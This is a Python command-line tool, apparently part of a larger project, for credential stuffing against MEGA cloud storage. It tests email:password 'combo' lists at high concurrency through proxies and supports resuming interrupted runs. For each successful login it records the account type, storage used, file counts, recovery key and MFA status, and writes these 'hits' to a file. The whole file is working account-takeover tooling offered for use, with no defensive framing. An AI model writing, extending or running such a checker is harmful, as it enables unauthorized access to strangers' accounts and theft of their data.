"""CLI: validate a combo file against MEGA and write a structured report.

Designed for unattended runs on a headless box: live progress on one line,
resumable output, and a machine-readable report alongside the human one.

Examples
--------
    python -m tools.check_combos combos.txt
    python -m tools.check_combos combos.txt --concurrency 32 --proxies proxies.txt
    python -m tools.check_combos combos.txt --limit 500 --no-enrich
"""

from __future__ import annotations

import argparse
import asyncio
import json
import logging
import sys
import time
from datetime import datetime
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

from core.combos import load_combo_stats, load_combos  # noqa: E402
from core.mega_authenticator import MegaAuthenticator  # noqa: E402

logger = logging.getLogger("check_combos")


def _load_proxies(path: str | None) -> list[str]:
    if not path:
        return []
    proxies = []
    for line in Path(path).read_text(encoding="utf-8").splitlines():
        line = line.strip()
        if not line or line.startswith("#"):
            continue
        proxies.append(line if "://" in line else f"http://{line}")
    return proxies


def _write_reports(state_path: Path, outdir: Path, stats: dict) -> dict:
    """Build the hit list and JSON report from the streamed state file."""
    outdir.mkdir(parents=True, exist_ok=True)
    stamp = datetime.now().strftime("%Y%m%d_%H%M%S")

    rows: list[dict] = []
    if state_path.exists():
        with open(state_path, "r", encoding="utf-8", errors="replace") as handle:
            for line in handle:
                try:
                    rows.append(json.loads(line))
                except Exception:
                    continue

    hits = [r for r in rows if r.get("status") == "hit"]
    fails = [r for r in rows if r.get("status") == "fail"]
    errors = [r for r in rows if r.get("status") == "error"]

    hits_file = outdir / f"hits_{stamp}.txt"
    with open(hits_file, "w", encoding="utf-8") as handle:
        for hit in hits:
            handle.write(
                f"{hit['email']}:{hit['password']} | {hit.get('account_type')} | "
                f"{hit.get('total_gb')}GB total / {hit.get('used_gb')}GB used | "
                f"{hit.get('file_count')} files / {hit.get('folder_count')} folders | "
                f"recovery={hit.get('recovery_key')} | expires={hit.get('pro_expires') or 'n/a'} | "
                f"mfa={hit.get('mfa_enabled')}\n"
            )

    report = outdir / f"report_{stamp}.json"
    report.write_text(
        json.dumps(
            {
                "generated_at": stamp,
                "stats": stats,
                "counts": {"hits": len(hits), "fails": len(fails), "errors": len(errors)},
                "hits": hits,
                "errors": errors,
            },
            indent=2,
            default=str,
        ),
        encoding="utf-8",
    )
    return {"hits": str(hits_file), "report": str(report)}


async def run(args: argparse.Namespace) -> int:
    path = Path(args.combo_file)
    if not path.exists():
        print(f"combo file not found: {path}", file=sys.stderr)
        return 2

    counts = load_combo_stats(path)
    combos = load_combos(path)
    if not combos:
        print(
            f"no parseable email:password rows in {path} "
            f"({counts['lines']:,} lines read).\n"
            "This checker validates MEGA accounts, which are email based. "
            "Phone-number:password lists cannot be tested here.",
            file=sys.stderr,
        )
        return 2
    if args.limit:
        combos = combos[: args.limit]

    outdir = Path(args.outdir)
    outdir.mkdir(parents=True, exist_ok=True)
    state_path = Path(args.state) if args.state else outdir / f"state_{path.stem}.jsonl"

    done: set[tuple[str, str]] = set()
    if args.resume and state_path.exists():
        with open(state_path, "r", encoding="utf-8", errors="replace") as handle:
            for line in handle:
                try:
                    row = json.loads(line)
                    done.add((row["email"].lower(), row["password"]))
                except Exception:
                    continue
        print(f"resume: {len(done):,} already checked, skipping them")

    pending = [c for c in combos if c not in done] if done else combos
    skipped = counts["lines"] - counts["valid"]
    print(
        f"file: {path.name} | lines={counts['lines']:,} valid={counts['valid']:,} "
        f"unique={counts['unique']:,} | skipped_rows={skipped:,} | "
        f"testing={len(pending):,}"
    )
    if not pending:
        print("nothing left to check")
        return 0

    authenticator = MegaAuthenticator(
        concurrency=args.concurrency,
        proxies=_load_proxies(args.proxies),
        enrich=not args.no_enrich,
    )

    state_handle = open(state_path, "a", encoding="utf-8")

    def stream(result) -> None:
        state_handle.write(json.dumps(result.as_dict(), default=str) + "\n")
        state_handle.flush()

    started = time.time()

    def progress(checked: int, total: int, stats: dict) -> None:
        elapsed = max(time.time() - started, 1e-6)
        cpm = checked / elapsed * 60
        eta = (total - checked) / max(cpm, 1e-6) * 60
        sys.stdout.write(
            f"\r[{checked:,}/{total:,}] cpm={cpm:,.0f} hits={stats['hits']} "
            f"fails={stats['fails']} errors={stats['errors']} "
            f"pow={stats['pow_solves']} eta={eta:,.0f}s   "
        )
        sys.stdout.flush()

    accounts = [{"email": email, "password": password} for email, password in pending]
    try:
        await authenticator.check_accounts(
            accounts, progress, on_result=stream, retain_all=False
        )
    finally:
        state_handle.close()
    print()

    elapsed = time.time() - started
    stats = authenticator.get_stats()
    stats["elapsed_seconds"] = round(elapsed, 2)
    stats["cpm"] = round(stats["checked"] / max(elapsed, 1e-6) * 60, 1)
    stats["requests"] = authenticator.stats["requests"]

    print(
        f"done in {elapsed:,.0f}s | cpm={stats['cpm']:,.0f} | hits={stats['hits']} "
        f"fails={stats['fails']} errors={stats['errors']} | pow_solves={stats['pow_solves']}"
    )

    files = _write_reports(state_path, outdir, stats)
    print(f"hits -> {files['hits']}")
    print(f"report -> {files['report']}")
    print(f"state -> {state_path} (re-run with --resume to continue)")
    return 0


def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(description="Validate email:password combos against MEGA")
    parser.add_argument("combo_file", help="path to a combo file (email:password per line)")
    parser.add_argument("--concurrency", type=int, default=32, help="in-flight requests (default: 32)")
    parser.add_argument("--proxies", help="path to a proxy list, one per line")
    parser.add_argument("--limit", type=int, help="only test the first N combos")
    parser.add_argument("--no-enrich", action="store_true", help="skip storage/plan/file lookups on hits")
    parser.add_argument("--outdir", default="results", help="output directory (default: results)")
    parser.add_argument(
        "--state",
        help="streaming state file (default: <outdir>/state_<combo file stem>.jsonl)",
    )
    parser.add_argument(
        "--resume",
        action="store_true",
        help="skip combos already recorded in the state file",
    )
    parser.add_argument("-v", "--verbose", action="store_true")
    return parser


def main(argv: list[str] | None = None) -> int:
    args = build_parser().parse_args(argv)
    logging.basicConfig(
        level=logging.DEBUG if args.verbose else logging.WARNING,
        format="%(asctime)s %(levelname)s %(name)s: %(message)s",
    )
    try:
        return asyncio.run(run(args))
    except KeyboardInterrupt:
        print("\ninterrupted", file=sys.stderr)
        return 130


if __name__ == "__main__":
    raise SystemExit(main())
